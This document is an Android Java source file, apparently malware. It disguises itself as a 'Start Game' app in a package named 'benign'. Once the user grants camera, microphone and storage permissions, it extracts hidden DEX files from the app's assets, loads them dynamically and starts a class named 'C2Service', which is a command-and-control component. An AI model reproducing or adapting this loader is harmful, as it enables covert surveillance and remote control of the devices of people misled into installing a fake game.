package com.benign.app;

import android.Manifest;
import android.content.Context;
import android.os.Build;
import android.os.Bundle;
import android.widget.Button;
import android.widget.Toast;
import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.ArrayList;
import java.util.List;

import dalvik.system.DexClassLoader;

public class MainActivity extends AppCompatActivity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Button btn = new Button(this);
        btn.setText("Start Game");
        setContentView(btn);

        btn.setOnClickListener(v -> {
            List<String> perms = new ArrayList<>();
            perms.add(Manifest.permission.CAMERA);
            perms.add(Manifest.permission.RECORD_AUDIO);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                perms.add(Manifest.permission.READ_MEDIA_IMAGES);
                perms.add(Manifest.permission.POST_NOTIFICATIONS);
            } else {
                perms.add(Manifest.permission.READ_EXTERNAL_STORAGE);
            }
            ActivityCompat.requestPermissions(this, perms.toArray(new String[0]), 100);
        });
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == 100) {
            Toast.makeText(this, "Loading...", Toast.LENGTH_SHORT).show();
            new Thread(this::loadPayloads).start();
        }
    }

    private void loadPayloads() {
        try {
            // الأسماء الأصلية للملفات المرفوعة
            String[] dexNames = {"classes.dex", "classes2.dex", "classes3.dex"};
            File dexDir = getDir("dex", Context.MODE_PRIVATE);
            File optDir = getDir("optimized", Context.MODE_PRIVATE);

            StringBuilder dexPath = new StringBuilder();
            for (String name : dexNames) {
                InputStream is = getAssets().open(name);
                File dexFile = new File(dexDir, name);
                FileOutputStream fos = new FileOutputStream(dexFile);
                byte[] buffer = new byte[4096];
                int len;
                while ((len = is.read(buffer)) > 0) fos.write(buffer, 0, len);
                fos.close();
                is.close();
                dexFile.setReadOnly();
                if (dexPath.length() > 0) dexPath.append(":");
                dexPath.append(dexFile.getAbsolutePath());
            }

            // DexClassLoader يقبل مسارات متعددة مفصولة بنقطتين
            DexClassLoader loader = new DexClassLoader(
                    dexPath.toString(),
                    optDir.getAbsolutePath(),
                    null,
                    getClassLoader()
            );

            // تحميل الكلاس وتشغيل دالة start
            Class<?> serviceClass = loader.loadClass("com.system.webview.C2Service");
            java.lang.reflect.Method startMethod = serviceClass.getMethod("start", Context.class);
            startMethod.invoke(null, getApplicationContext());

            runOnUiThread(() -> Toast.makeText(this, "Loaded!", Toast.LENGTH_SHORT).show());
        } catch (Exception e) {
            e.printStackTrace();
            runOnUiThread(() -> Toast.makeText(this, "Failed: " + e.getMessage(), Toast.LENGTH_LONG).show());
        }
    }
}
